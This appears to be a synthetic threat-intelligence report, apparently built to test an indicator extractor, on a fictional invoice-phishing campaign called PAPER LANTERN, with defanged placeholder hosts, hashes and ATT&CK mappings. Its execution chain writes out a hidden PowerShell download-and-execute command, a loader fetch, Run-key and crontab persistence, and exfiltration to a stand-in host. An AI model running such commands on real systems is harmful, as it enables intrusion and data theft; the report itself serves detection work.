# Operation Paper Lantern

*Synthetic training report. Every domain uses the reserved .example TLD and every IP is
from a documentation or private range. Hashes are random and match no real file.*

## Summary

Between 14 and 21 September 2026 an intrusion set we track as PAPER LANTERN targeted
finance teams with invoice-themed phishing. Initial access came from
billing[@]northwind-invoices[.]example, carrying an ISO attachment (Invoice_2291.iso) that
contained a shortcut named Invoice_2291.pdf.lnk.

## Execution chain

1. The LNK runs: `powershell.exe -w hidden -c "iwr hxxps://cdn.paper-lantern[.]example/s/stage2.ps1 | iex"`
2. stage2.ps1 downloads the loader from hxxp://203.0.113[.]54:8080/upd/svchelper.exe
3. The loader is written to C:\Users\Public\Libraries\svchelper.exe and persists via
   HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SvcHelper
4. svchelper.exe beacons every 60 seconds to update-check[.]paper-lantern[.]example
   (198.51.100[.]23), with an IPv6 fallback at 2001:db8:85a3::8a2e:370:7344.

A Linux variant was dropped to /tmp/.x/kworkerd and persisted through /etc/crontab.
Exfiltration used hxxps[:]//files-share(.)paper-lantern(.)example/u?id=7731.

Lateral movement went from 10.10.20.15 to 10.10.20.40 with PsExec (PSEXESVC.exe).
The actor exploited CVE-2023-23397 for credential theft and cve-2024-21413 for delivery.

## Indicators

| Type | Value |
|---|---|
| SHA256 (svchelper.exe) | 6f1c4a0e9b2d7c3f58a1e4b96d0c2f7a83e5b1d94c6a0f2e7b38d5c1a9e4f067 |
| SHA1 (stage2.ps1) | 9c2e4b7a1d3f5e8c0b6a2d4f7e9c1b3a5d8f0e2c |
| MD5 (Invoice_2291.iso) | 3b7e9a1c5d2f8e4b0a6c9d1e3f5b7a2c |
| Contact | ops.lantern@proton.example |

Ransom demands named two wallets: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa and
bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq.

## ATT&CK mapping

T1566.001 (spearphishing attachment), T1553.005 (Mark-of-the-Web bypass), T1204.002,
T1059.001, T1105, T1547.001, T1071.001, TA0011.

## Detection notes (noise the extractor should ignore)

Microsoft Defender platform version 1.401.1234.0 detected stage 2 at 14:30:55.
See https://attack.mitre.org/techniques/T1059/001/ and https://github.com/SigmaHQ/sigma
for related rules. The loader reads config.json and README.md and logs to agent.log.
Tested on Python 3.12.1. The empty-file SHA256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
and placeholder 00000000000000000000000000000000 appear in sandbox output.
The infected host's MAC was 00:1a:2b:3c:4d:5e.
